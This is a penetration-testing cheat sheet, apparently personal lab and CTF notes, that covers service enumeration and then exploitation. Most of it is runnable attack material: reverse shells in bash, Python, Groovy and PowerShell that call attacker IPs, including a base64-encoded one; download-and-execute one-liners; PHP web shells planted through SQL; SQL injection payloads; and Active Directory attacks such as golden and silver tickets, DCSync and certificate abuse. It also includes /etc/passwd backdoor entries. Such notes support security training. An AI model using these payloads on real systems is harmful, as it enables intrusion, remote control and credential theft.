ldapsearch -x -H ldap://$ip -b "dc=local,dc=htb" -D "$user@$dom" -w $pass
```

## FTP (21)
```bash
ftp ftp://anonymous:anonymous@$ip  # Check anonymous access
put test.txt  # Check write permissions
wget -r ftp://anonymous:anonymous@$ip -P ftpfiles  # Download all files recursively
wget -r --ftp-list-options="-a" ftp://anonymous:anonymous@$ip -P ftpfiles  # All

# Note: If `ls` hangs, use the `passive` command and try again

hydra -L common_usernames.txt -P common_usernames.txt ftp://$ip
```

## TFTP (69/UDP)
```bash
nmap -T4 -sU -p 69 --script "*tftp*" $ip
tftp $ip
get $file
```

## DNS (53)
```bash
dig axfr @$ip domain.com  # Zone transfer

# Subdomain brute-forcing
## DNS
gobuster dns --domain local.htb -w $SUBDOMS20K  # Slow
dnsx -w $SUBDOMS100k -d FUZZ.site.htb -resp  # Never used before, but is for DNS
## VHOST
gobuster vhost -u http://site.htb -w $SUBDOMS100k --append-domain site.htb  # VHost
ffuf -w $SUBDOMS100k -H "Host: FUZZ.site.htb" -u http://site.htb # -fs 8300-8330

# Finding IPs if the domain is already known and you're in the network
host $dom_or_hostname
nslookup $dom_or_hostname  # Windows

# Rarely useful
dnsrecon -d megacorpone.com -t std  # Could find some extra info
host -t ns $dom  # Finds name servers
host -t aaaa $dom  # IPv6 hostname -> follow up with port scan
host -t mx $dom  # Finds mail servers
host -t txt $dom
```

## RDP (3389)
```bash
# Connect over RDP
xfreerdp3 /u:$user /p:$pass /v:$ip
xfreerdp3 /cert:ignore /dynamic-resolution /d:$dom /u:$user /p:$pass /v:$ip /drive:$PWD,z  # Append /sec:tls if you encounter STATUS_INVALID_WORKSTATION and/or ERRCONNECT_AUTHENTICATION_FAILED
rdesktop $ip -u $user -p $pass -d $dom

# Shell only -> has never worked for me before though
xfreerdp3 /u:$user /p:$pass /v:$ip /cert:ignore /app:"cmd.exe" 
```

## PostgreSQL (5432/5437)
```bash
psql -h $ip -p 5432 -U postgres -W  # Attempt to log in with default creds
hydra -L users.txt -P passwords.txt postgres://$ip

# git clone https://github.com/b4keSn4ke/CVE-2019-9193 (Auth. RCE 9.3-12.3 )
python3 cve-2019-9193.py -i $ip -p 5437 -c whoami -U postgres -P postgres
```

## NFS (2049)
```bash
showmount -e $ip
sudo mount -t nfs $ip:/path/from/showmount ./mnt_nfs

# NFSWolf (cargo install nfswolf) analysis
## Recon
nfswolf scan $ip
nfswolf analyze --json results.json $ip
## Exported share escape through NFS root filesystem file handle generation
nxc nfs $ip --ls '/'
nfswolf escape $ip:/path/from/showmount
```

## SMTP (25, 587)
```bash
# Manual mail sending and auth creds checking
telnet $ip 25
VRFY $user  # Response 252 means it might exist, response 550 means it doesn't
HELO dom.htb
AUTH LOGIN  # OR `AUTH LOGIN PLAIN`
# Read/provide cred info in base64

# Username enum
smtp-user-enum -M VRFY -U users.txt -t $ip

# Send phishing email (authenticated) -> mail domain can be @localhost if needed
## With auth
swaks -t $targetUserMail -t $targetUserMail2 --from $user@dom.com --attach @config.Library-ms --server $mail_server_ip --body @body.txt --header "Subject: Staging Script" --suppress-data -ap $pass
## Without auth
swaks -t target@localhost --from duncan@localhost --attach @revy.odt --server $ip --body @body.txt --header "Subject: Company Contacts Spreadsheet" -n

# Local enum
cat /var/mail/* /var/spool/mail/*
```

## IMAP (143, 993)
```bash
# Credential brute-force over IMAP. Can try smtp as well, though it might fail.
hydra -L users.txt -p $pass -t 1 imap://mailing.htb  # Try with both the raw username and username@domain.htb if a domain is available

# User mailbox enum (authenticated)
## Note that commands might have to start with "A1" instead
telnet $ip 143
1 LOGIN $user $pass
1 LIST "" *
1 SELECT INBOX
1 FETCH $mail_id all
1 FETCH $mail_id body[text]
...
1 LOGOUT

# User mailbox enum with curl
curl "imap://$ip" --user $user:$pass # Finds name of mailbox, e.g., INBOX
curl "imap://$ip/$mailbox?ALL" --user $user:$pass  # or imaps:// for port 993
curl "imap://$ip/INBOX;UID=1" --user $user:$pass  # Fetches mail
```

## SNMP (161/UDP)
```bash
# Extract info from Windows machines running SNMP
snmpwalk -c public -v1 $ip 1.3.6.1.4.1.77.1.2.25  # Usernames
snmpwalk -c public -v1 $ip 1.3.6.1.2.1.25.4.2.1.2  # Processes
snmpwalk -c public -v1 $ip 1.3.6.1.2.1.6.13.1.3  # Listening ports

# System info
snmpget -v2c -c public $ip SNMPv2-MIB::sysDescr.0  # uname -a
snmpwalk -v2c -c public $ip 1.3.6.1.2.1.4.22  # IP addresses
snmpwalk -v2c -c public $ip HOST-RESOURCES-MIB::hrSystem
snmpwalk -v2c -c public $ip HOST-RESOURCES-MIB::hrStorage
snmpwalk -v2c -c public $ip HOST-RESOURCES-MIB::hrSWRunTable

# Info on SNMP "extend" entries, which can run custom commands -> the output value after "=" is the command's output
snmpwalk -v1 -c public $ip NET-SNMP-EXTEND-MIB::nsExtendOutputFull
snmpwalk -v1 -c public $ip NET-SNMP-EXTEND-MIB::nsExtendOutputFull."\"EXTENDNAME\""

# Enum entire MIB tree
snmpwalk -v1 -c public $ip

# Check for community strings used by IP
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings-onesixtyone.txt $ip

# Info gathering and write access check
snmp-check -c public $ip > snmp_info.txt  # Try with `-v 2c` as well
snmp-check -w $ip

# Nmap SNMP scripts
nmap -T4 -sU -p 161 --script "snmp*" $ip > snmp_info.txt

# Required tooling to resolve "snmpwalk: Cannot find module" errosr
sudo apt-get install snmp-mibs-downloader
```

## VNC (5900, 5901)
```bash
# Decrypt binary VNC password file (https://github.com/jeroennijhof/vncpwd)
echo -n 'BFE825DE515A335BE3' | xxd -r -p > vncpwdfile
vncpwd vncpwdfile

# Decrypt VNC password string
echo -n "$vnc_pass" | xxd -r -p | openssl enc -des-cbc --nopad --nosalt -K e84ad660c4721ae0 -iv 0000000000000000 -d -provider legacy -provider default | hexdump -Cv

# UltraVNC password file: ultravnc.ini
```

## Squid Proxy (3128)
```bash
curl -x http://$ip:3128 http://$local_ip/test.txt  # Check if proxy can be used without auth
# git clone https://github.com/aancw/spose.git -> scan ports on $ip through proxy
python3 spose.py --proxy http://$ip:3128 --target $ip # --allports
```

## Finger (79)
```bash
finger @$ip  # Generic user info
finger $username@$ip  # User info
finger-user-enum.pl -U users.txt -t $ip | grep Login # User enum
```

## RPC (111)
```bash
# The "portmapper" service runs on port 111 itself to map ports to services. Other services can give an indication of what's running or which other ports to enumerate
rpcinfo $ip
```

## Node debugger (9229)

```bash
node inspect $ip:9229
debug> exec("process.mainModule.require('child_process').exec('echo L2Jpbi9iYXNoIC1jICdiYXNoIC1pID4mIC9kZXYvdGNwLzEwLjEwLjE1LjE4Ni80NDMgMD4mMSc= | base64 -d | bash')")
```

## Misc ports
### 3000

Often HTTP, can be RubyOnRails HTTP server

### 3573

HP Power Manager
```bash
# HP Power Manager buffer overflow exploit
git clone https://github.com/CountablyInfinite/HP-Power-Manager-Buffer-Overflow-Python3.git
msfvenom -p windows/shell_reverse_tcp LHOST=$local_ip LPORT=443  EXITFUNC=thread -b '\x00\x1a\x3a\x26\x3f\x25\x23\x20\x0a\x0d\x2f\x2b\x0b\x5'  # Place in exploit
python3 hp_pm_exploit_p3.py $ip 80 443
```

### 8021

FreeSWITCH

### 8090
Often HTTP, can be Confluence server

## Unknown ports
```bash
# Google/DuckDuckGo thoroughly since it might be LHF for a public RCE exploit
ddgr port $port exploit
ddgr port $port exploit site:github.com
```

# Databases
## MySQL
Enumeration
```bash
# Extract data from a custom database
# mysql --user=user --password=pass -D dbname
mysql -u $user -p  # locally
mysql -h $ip -u $user -p"$pass"  # --skip-ssl -D dbname
mysql -h $ip -u $user -p"$pass" -e "select * from users;" -D $db_name

# mysql commands
show databases;
use $db_name;
show tables;
show columns from $table_name;
select * from $table_name;

# Update DB user passwords, e.g., for authenticated RCE exploits
UPDATE $user_table SET password='pass' WHERE username='admin';

# Extract MySQL version and database users
select version();
select system_user();
SELECT user, authentication_string FROM mysql.user;

# File upload (no append/overwrite)
SELECT '<?php echo system($_GET["cmd"]) ?>' INTO OUTFILE 'C:/xampp/htdocs/rev.php'
SELECT "<?php system($_GET['cmd']);?>" INTO OUTFILE "/var/www/html/revy.php";

# File contents retrieval
SELECT LOAD_FILE('/etc/passwd');
# SELECT LOAD_FILE('0x2F6574632F706173737764');  # echo -n '/etc/passwd' | xxd -p
CREATE TABLE pwn( line blob ); LOAD DATA INFILE '/etc/passwd' INTO TABLE pwn; SELECT * from pwn;  # Destination table required
```

MySQL injection
```ini
# Checking for SQLi and using it for auth bypass
a' -- //
a' OR 1=1 -- //
a' LIMIT 1; -- //

# Data exfiltration through error/debugging response (in-band SQLi)
' or 1=1 in (select version()) -- //
' or 1=1 in (select password from users) -- //
' or 1=1 in (select password from users where username='john') -- //

# UNION-based
' ORDER BY N-- //                         # Find number of columns
a%' UNION SELECT 'a', 1, 'c' -- //        # Match values and their types to columns
## Databases, tables, columns if you have unlimited output rows and columns
a%' union select null, table_name, column_name, table_schema, null from information_schema.columns where table_schema=database() -- //
## Databases, tables, columns if you have limited output
a%' UNION SELECT null, group_concat(schema_name), null from information_schema.schemata -- //
a%' UNION SELECT null, group_concat(table_name), null from information_schema.tables where table_schema="$database_name" -- //
a%' UNION SELECT null, group_concat(column_name), null from information_schema.columns where table_name="$table_name" -- //
# Direct data exfiltration
a%' UNION SELECT null, username, password FROM users -- //

# Boolean-based to find database name
searchstr' AND 1=1 -- //
validstr' AND (ascii(substr((select database()),1,1))) > 65 -- //
validstr' AND (ascii(substr((select database()),1,1))) > 66 -- //  # Repeat
# TODO: Come up with more Boolean-based queries

# Time-based
a' AND IF (1=1, sleep(3),'false') -- //      # Sleep 3s if the query was successful

# File upload
a' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/revy.php" -- //
```

MySQL root user UDF command execution

```bash
# Windows
## Prepare file locally
cp  /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll .
## Upload UDF file to the right path on the target
certutil -urlcache -split -f http://$(lhost)/lib_mysqludf_sys_64.dll  "C:\\MySQL\\lib\\plugin\\lib_mysqludf_sys_64.dll"
## Create function and execute commands
$pass = "somePassword"
mysql -u root -p"$pass" -e "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';"
mysql -u root -p"$pass" -e "SELECT sys_eval('whoami');"
```

## PostgreSQL
```bash
psql -h $ip -p 5432 -U postgres -d $db_name

# Database enum
\list  # Lists databases
\connect $db_name
\dt  # Lists tables
\d $table_name  # List columns
SELECT * FROM column_name LIMIT 10;

# Download and run files for reverse shell
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'wget http://192.168.216.30/nc';
DELETE FROM cmd_exec;
COPY cmd_exec FROM PROGRAM 'nc -n 192.168.234.30 5437 -e /usr/bin/bash';
# Automated with https://github.com/b4keSn4ke/CVE-2019-9193
python3 cve-2019-9193.py -i $ip -p 5437 -c whoami -U postgres -P postgres
```

## MSSQL
```bash
# KRB5CCNAME=administrator.ccache impacket-mssqlclient $dc -dc-ip $dc -k
impacket-mssqlclient $dom/$user:$pass@$ip  # `-windows-auth` to force NTLM auth
SELECT name FROM master..sysdatabases;  # Databases
SELECT name FROM $dbname..sysobjects WHERE xtype = 'U';  # Tables

# Also valid
SELECT name from sys.databases;
SELECT table_name FROM $dbname.information_schema.tables;
SELECT * from $dbname.dbo.$tablename;
use $db_name;

# Find users to impersonate and impersonate them
SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE'
EXECUTE AS LOGIN = '$target_user'

# Database users and metadata
SELECT @@version;
SELECT user();
select name from sys.sql_logins;
select name,password,sid from master.dbo.sysusers;  # Legacy
SELECT DB_NAME(0);  # Or other database indices

# Command execution
enable_xp_cmdshell;
xp_cmdshell whoami

# Direct MSSQL query for xp_cmdshell
EXECUTE sp_configure 'show advanced options', 1; RECONFIGURE; EXECUTE sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXECUTE xp_cmdshell 'whoami';

# Local interaction tool on Windows
sqlcmd -S localhost -U $user -P $pass -d $db
sqlcmd -S localhost -q "SELECT @@version;"
sqlcmd -S tcp:$dc.$dom,1433 -E -d $db  # Use Kerberos authentication
```

MSSQL injection
```ini
# Comments
--
';--
';-- -

# Command execution
'; EXEC xp_cmdshell 'ping 127.0.0.1'; --
'; EXEC master.dbo.xp_cmdshell 'ping 127.0.0.1'; --
'; EXECUTE sp_configure 'show advanced options', 1; RECONFIGURE; EXECUTE sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXECUTE xp_cmdshell 'ping 127.0.0.1'; ---- -
```

## SQLite3
```bash
sqlite3 dbname.db
.tables
pragma table_info($tableName);
SELECT * from table;
```

## Oracle
```bash
sqlplus $user/$pass//$ip:1521/$servicename
usql oracle://$user:$pass@$ip:1521/$servicename
```

# Exploitation
## Reverse shells
Netcat
```bash
nc 10.10.14.7 443 -e /bin/bash
```

Bash
```bash
/bin/bash -c 'bash -i >& /dev/tcp/192.168.45.224/443 0>&1'
# URL-encoded: /bin/bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/192.168.45.224/443%200%3E%261%27

rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc 127.0.0.1 443 > /tmp/f

wget http://192.168.45.223/revy.elf -O /tmp/revy;chmod +x /tmp/revy;/tmp/revy
curl http://192.168.45.223/revy.elf -o /tmp/revy;chmod +x /tmp/revy;/tmp/revy

0<&196;exec 196<>/dev/tcp/192.168.45.223/443; sh <&196 >&196 2>&196
```

Powershell
```powershell
powershell -c iex (wget http://192.168.45.223/revy.ps1)
powershell -c iex (wget -UseBasicParsing http://192.168.45.223/revy.ps1)

msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.223 LPORT=443 -f psh-cmd
```

Python
```bash
python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.45.216",80));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'

echo "python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.10.14.4\",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'"
```

Groovy
```groovy
String host="10.10.14.2";
int port=443;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## Reverse shell payload generation
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f exe -o revy.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f elf -o revy.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f psh-cmd
```

## Shell upgrade
```bash
python -c 'import pty;pty.spawn("/bin/bash")'
# Alternative: `script -qc /bin/bash /dev/null`
# Ctrl + Z to background the process
stty size;stty raw -echo;fg  # Local

# In reverse shell
reset
export SHELL=bash
export TERM=xterm-256color
stty rows <num> columns <cols>  # Should have these from `stty size` earlier

# Using PowerShell from cmd.exe shells
powershell -c -
```

## AD exploits
### Listen for credentials
```bash
sudo responder -I tun0
john --format=netntlmv2 --wordlist=$ROCKYOU user_netntlm.txt 
```

### Relay credentials
```bash
# Relay eavesdropped credentials to target $ip for command execution
# This is useful when an eavesdropped NTLM hash is uncrackable -> still prefer PtH
impacket-ntlmrelayx --no-http-server -smb2support -t $ip -c whoami
```

### ASREProasting
Obtain Ticket-Granting Ticket (TGT) ASREP hashes for users with `Do not require Kerberos preauthentication` set
```bash
# Linux
impacket-GetNPUsers -dc-ip $ip -usersfile users.txt $dom/
# nxc ldap $ip -u $user -p $pass --asreproast ASREProastables.txt --kdcHost $dc

# Windows
./Rubeus.exe asreproast /outfile:ASREProastables.txt  # /format:hashcat # Default is john
```

### Kerberoasting
Obtain Service Principal Name (SPN) TGS-REP hashes and crack them
```bash
# Linux
impacket-GetUserSPNs $dom/$user:$pass -dc-ip $ip -request -save -outputfile svc_tgsrep_hash.txt

# Windows
./Rubeus.exe kerberoast /outfile:kerberoastables.txt
```

### Silver ticket attack
Impacket silver ticket attack (Linux) for authentication to a service
```bash
# Kerberoast (or retrieve credentials for service user in another way)
impacket-GetUserSPNs $dom/$user:$pass -dc-host $dc -k  # Find SPNs
impacket-GetUserSPNs $dom/$user:$pass -dc-host $dc -k -request # Obtain hashes
john --wordlist=/usr/share/wordlists/rockyou.txt svc_user_hash.txt

# Access service by impersonating Administrator with a crafted service ticket
dom_sid='S-1-5-21-...'  # Obtain with `nxc ldap $ip --get-sid` or `Get-ADDomain`
ntlm=$(ntlmgen $pass)
spn='SVCname/dc1.local.htb:1337'

# Actual attack -> ntlm is the service's, administrator is the user to impersonate
impacket-ticketer -nthash $ntlm -domain-sid $dom_sid -domain $dom -dc-ip $dchost -spn $spn administrator  # Might have to use `-user-id 500` as well
KRB5CCNAME=administrator.ccache impacket-* $dchost -dc-ip $dchost -k
```

Mimikatz silver ticket attack (Windows)
```bash
# get required info
nxc ldap $ip -u $user -p $pass --get-sid  # Get domain SID. Also: `whoami /user`
impacket-GetUserSPNs $dom/$user:$pass -dc-ip $ip -request  # Get SPN

# Craft the service ticket and inject it into memory
## $target_host_fqdn is a host on which the service is running -> use the full FQDN, e.g., web04.corp.com
## $service is the service/protocol, e.g., http, mssql, cifs, etc. -> equal to the first part of the SPN
## $user_to_impersonate can be administrator or a similarly strong user
## $dom is the full FQDN, e.g., corp.com
./mimikatz.exe "token::elevate" "privilege::debug" "kerberos::golden /sid:$dom_sid /domain:$dom /ptt /target:$target_host_fqdn /service:$service /rc4:$svc_ntlm /user:$user_to_impersonate" "exit"

klist  # Verify

# Alternatively, import a previously created ticket
imopacket-ticketconverter ticket.ccache ticket.kirbi
./mimikatz.exe "token::elevate" "privilege::debug" "kerberos::ptt ticket.kirbi" "exit"
```

### Golden ticket attack
Use a golden ticket (TGT for krbtgt) for persistence or cross-domain pass-the-ticket authentication
Windows
```bash
.\mimi.exe "privilege::debug" "kerberos::purge" "exit"
# $user = user for which the ticket will be crafted. Must be an existing user.
.\mimi.exe "token::elevate" "privilege::debug" "kerberos::golden /user:$user /domain:$dom /sid:$dom_sid /krbtgt:$krbtgt_nt_hash /ptt" "exit"
klist  # Verify

# Use the ticket directly
.\PsExec64.exe \\dc01 cmd.exe

# Export ticket for later use
./mimi.exe "token::elevate" "privilege::debug" "kerberos::list /export" "exit"
```

Linux
```bash
impacket-ticketer -aesKey $krbtgt_aes256_key -domain $dom -domain-sid $sid Administrator -extra-pac  # "Administrator" has to be an existing user
```
### GenericAll rights over DC computer
Resource-Based Constrained Delegation attack
```powershell
# Requires uploading powerview.ps1, powermad.ps1, and Rubeus.exe
. .\powermad.ps1
. .\powerview.ps1

$TargetComputer = "dc"  # Replace with target computer name, often the DC's name
$dom = "support.htb"
$dcfqdn = "$TargetComputer.$dom"

# Add a new machine account that we control
New-MachineAccount -MachineAccount duncancomputer -Password $(ConvertTo-SecureString 'duncanisgoed!' -AsPlainText -Force)
$evilComputerSid = Get-DomainComputer duncancomputer | Select -Expand objectsid

# Build the new raw security descriptor with this computer account as the principal
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($evilComputerSid))"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $TargetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

# Use Rubeus.exe to create and pass a TGT
.\Rubeus.exe hash /password:duncanisgoed! /user:duncancomputer /domain:"$dom"
.\Rubeus.exe s4u /user:duncancomputer$ /rc4:C46DF8CD79B9A923564B9DF1D4B9189A /impersonateuser:administrator /msdsspn:cifs/"$dcfqdn" /ptt  # Verify that the RC4 matches the output of the previous command

# Copy the last ticket of the output of the previous `Rubeus.exe s4u` command into ticket.kirbi.b64 on your Linux machine
base64 -d ticket.kirbi.b64 > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache  # ccache is Lin, kirbi is Win
KRB5CCNAME=ticket.ccache impacket-psexec $dom/administrator@$targetcomputer.$dom -k -no-pass # Requires dc.support.htb to be defined in /etc/hosts. Necessary for some reason.
```

### GenericAll rights over group
```powershell
. ./powerview.ps1
# Add creds if not logged in as a user with the required permissions
# $SecPassword = ConvertTo-SecureString 'password' -AsPlainText -Force
# $Cred = New-Object System.Management.Automation.PSCredential($username, $SecPassword)
# Add-DomainGroupMember -Identity "$groupName" -Members "$user" -Credential $Cred

# Add ourselves to the group
Add-DomainGroupMember -Identity "$groupName" -Members "$user"
# Alternative: net group "$groupName" $user /add /domain
net group "$groupName"  # Verify
```

### GenericAll/GenericWrite over user
```bash
# Attempt to get krb5tgs hash to crack it with `john`
targetedKerberoast.py -v -d $dom -u $user -p $pass  # Gets hashes accessible from $user

# Change target's password
net rpc password $target_user 'Duncanis1337!' -U $dom/$user%$pass -S $dc_ip
# Alternatives
## rpcclient -U $user%$pass $ip -c 'setuserinfo2 $target_user 23 Duncanis1337!'
## ldap_shell $dom/$user:$pass

# Shadow credentials attack to obtain NTLM hash
certipy-ad shadow auto -username $user@$dom -hashes $ntlm -account $target_user -target $dom -dc-ip $ip  # Try with `ldap-scheme ldap` appended if you encounter ssl errors, e.g., "socket ssl wrapping error"

# PowerShell exploitation steps ti change password (doesn't work for GenericWrite!)
. ./powerview.ps1
$newPassword = ConvertTo-SecureString 'Duncanis1337!' -AsPlainText -Force
Set-DomainUserPassword -Identity $targetUser -AccountPassword $newPassword
```

### ForceChangePassword or AllExtendedRights over user
```powershell
net rpc password $target_user 'Duncanis1337!' -U $dom/$user%$pass -S $dc_ip

. ./powerview.ps1
$newPassword = ConvertTo-SecureString 'Duncanis1337!' -AsPlainText -Force
Set-DomainUserPassword -Identity $targetUser -AccountPassword $newPassword
```

### WriteOwner over group
```bash
# Attack chain: give ourselves permissions to write to the group's owner and make ourselves the owner -> add self to the group
impacket-owneredit -dc-ip $ip -action 'write' -new-owner $user -target Management $dom/$user:$pass  # Edit owner. Repeat to verify the edit was successful.
impacket-dacledit -action 'write' -rights WriteMembers -principal $user -target-dn "$targetGroupDistinguishedName" $dom/$user:$pass  # Give us the permission to add members
net rpc group addmem "$group" $user -U $dom/$user%$pass -S $ip  # Add self to group
nxc ldap $ip -u $user -p $pass --groups "$group"  # Verify group membership
```

### GenericWrite over Default Domain Policy
```bash
# May have to absue WriteOwner or WriteDacl before getting GenericWrite as $user
git clone https://github.com/Hackndo/pyGPOAbuse.git

gpo_id='31B2F340-016D-11D2-945F-00C04FB984F9'  # Found in BloodHound under the "Distinguished Name" of the Default Domin Policy, which is a GPO
uv run ./pygpoabuse.py $dom.com/$user:$pass -gpo-id $gpo_id -dc-ip $dc_ip -f -command $msfvenom_pshcmd  # Wait several minutes for it to work

# Run the default command to add local admin john:H4x00r123..
uv run ./pygpoabuse.py $dom.com/$user:$pass -gpo-id $gpo_id -dc-ip $dc_ip -f
```

### DCSync rights
```bash
impacket-secretsdump $dom/$user:$pass@$ip -outputfile hashes.txt
evil-winrm -i $ip -u administrator -H $admin_hash
```

### WriteDacl rights
```powershell
# Add permissions for a DCSync, then perform a DCSync
. ./powerview.ps1
$SecPassword = ConvertTo-SecureString 'password' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential($user, $SecPassword)
DomainObjectAcl -Credential $Cred -PrincipalIdentity $user -TargetIdentity 'local.htb\Domain Admins' -Rights DCSync
```

### AllowedToDelegate permission over the DC
```bash
# Check the retrieved LDAP domain info (ldapsearch -x -H ldap://$ip -b 'dc=local,dc=htb') to find the domain SPN over which the user actually has AllowedToDelegate permissions, i.e., WWW/dc.intelligence.htb
# Also requires you to have that same DC server added to /etc/hosts, i.e., dc.local.htb, not just local.htb
impacket-getST -spn 'WWW/dc.local.htb' -impersonate 'administrator' -hashes :$user_hash $dom/$user  # $user is the user with the AllowedToDelegate permission
KRB5CCNAME=*.ccache impacket-wmiexec -k -no-pass administrator@dc.local.htb
```

### ReadGMSAPassword privilege
```bash
# Linux
nxc ldap $ip -u $user -p $pass --gmsa
nxc smb $ip -u $gmsa_user -H $gmsa_hash

# Windows
## https://github.com/rvazarkar/GMSAPasswordReader
./GMSAPasswordReader.exe --accountname 'svc_apache'  # Use the "rc4_hmac" hash as NTLM hash for authentication
nxc smb $ip -u $gmsa_user -H $gmsa_rc4_hash
nxc winrm $ip -u $gmsa_user -H $gmsa_rc4_hash
```

### ReadLAPSPassword permission
LAPS (Local Administrator Password Solution) password read
```bash
# Get LAPS passwords of the local Administrator account on all computers
python3 pyLAPS.py --action get -d $ip -u $user -p $pass
nxc smb $ip -u administrator -p $lapspass

# Alternative option to read LAPS passwords
bloodyAD --host $ip -d $dom -u $user -p $pass get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

### Fix time synchronisation errors
Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```bash
sudo ntpdate $ip
```

### Get System shell as local admin
Create a service and start it as LocalSystem
```powershell
# sc.exe create revysvc binPath= "C:\Windows\System32\cmd.exe /c $msfvenom_pshcmd" start= auto
sc.exe create revysvc binPath= "C:\Users\Administrator\revy.exe" start= auto
sc.exe start revysvc
```

### AD group membership exploits
AD Recycle Bin
```bash
# Find information from the recycle bin
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
Get-ADObject -Filter {displayName -eq "displayname"} -IncludeDeletedObjects | Restore-ADObject  # Attempt to restore object, though this may not be permitted
```

### AD certificate template exploits
ESC9
```bash
user1=owned_user  # user1 should have GenericAll/Write over user2
user2=owner_user2
user3=administrator
user1_ntlm=ffffffffffffffffffffffffffffffff
user2_ntlm=ffffffffffffffffffffffffffffffff\

# Obtain NTLM for user2 if necessary
# certipy-ad shadow auto -username "$user1@$dom" -hashes $user1_ntlm -account user2

# Set user2's UPN to user3, then request a certificate with user2 and authenticate as user 3 with the obtained certificate
certipy-ad account update -username "$user1@$dom" -hashes $user1_ntlm -user $user2 -upn $user3  # Change user2's UPN to $user3
certipy-ad req -username "$user2@$dom" -hashes $user2_ntlm -target DC01 -ca 'certified-DC01-CA' -template 'CertifiedAuthentication'  # Request certificate as $user2. Get certificate authority (CA) and template name from the vulnerable certificate info retrieved earlier
certipy-ad account update -username "$user1@$dom" -hashes $user1_ntlm -user $user2 -upn "$user2@$dom"  # Change $user2's UPN back
certipy-ad auth -pfx "$user3.pfx" -domain "$dom" -dc-ip $ip  # Authenticate using the certificate we obtained for $user3  # Got administrator hash
```

# Linux exploits
## Writable /etc/passwd
```bash
# echo 'duncan:duncanisgoed:0:0:root:/root:/bin/bash' >> /etc/passwd
echo 'duncan::0:0:root:/root:/bin/bash' >> /etc/passwd
su duncan
```

## Writable /etc/shadow
```bash
echo "duncan:$(openssl passwd duncanisgoed):20057:0:99999:7:::" >> /etc/shadow
```

## Linux group membership exploits
lxd/lxc (Linux Container manager)
```bash
# Download lxd.tar.xz and rootfs.squashfs for an alpine image from https://images.lxd.canonical.com/
wget http://192.168.45.223/lxd.tar.xz
wget http://192.168.45.223/rootfs.squashfs
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine  # ; lxc image list
lxc init alpine revy -c security.privileged=true  # ; lxc list
lxc config device add revy host-root disk source=/ path=/mnt/root recursive=true
lxc start revy
lxc exec revy /bin/sh
```

disk
```bash
# Disk group members have read access to all files and write access to files not requiring root privileges

# Read interesting files
df -h # Find where "/" is mounted
debugfs /dev/sda1  # Or wherever "/" is mounted
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow

# Write files
debugfs -w /dev/sda1
dump /tmp/authorized_keys /home/user2/.ssh/id_rsa
```

admin
```bash
pkexec "/bin/sh"  # Requires current user's password

# Workaround for "not authorized" error
echo $$  # Get PID from session 1
pkttyagent --process $pid_from_session_one
pkexec "/bin/sh"
```

# Windows exploits
## AlwaysInstallElevated
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f msi -o revy.msi
msiexec /i revy.msi  # Quiet, no UI

# Second attempt if the first one doesn't work
msiexec /quiet /qn /i revy.msi  # Quiet, no UI
```

## Unquoted service path
```powershell
# Confirm the relevant directory is writable -> Check for "RW $someOwnedGroup"
sc.exe qc $svc
.\accesschk.exe /accepteula -uwdq "C:\Program Files\UnquotedSvcDirectory\"

# Copy payload binary to intercept the path (e.g., path includes "Partial Name")
copy C:\Users\Public\revy.exe "C:\Program Files\UnquotedSvcDirectory\Partial.exe"
net start $svc
```

## Stored credentials
```powershell
# Find credentials and run program with them
cmdkey /list
runas /savecred /user:$user C:\Users\Public\revy.exe
```

## Writable service registry entry
```powershell
reg add HKLM\SYSTEM\CurrentControlSet\services\$svc /v ImagePath /t REG_EXPAND_SZ /d C:\Users\Public\revy.exe /f
```

## Writable AutoRun executables
```powershell
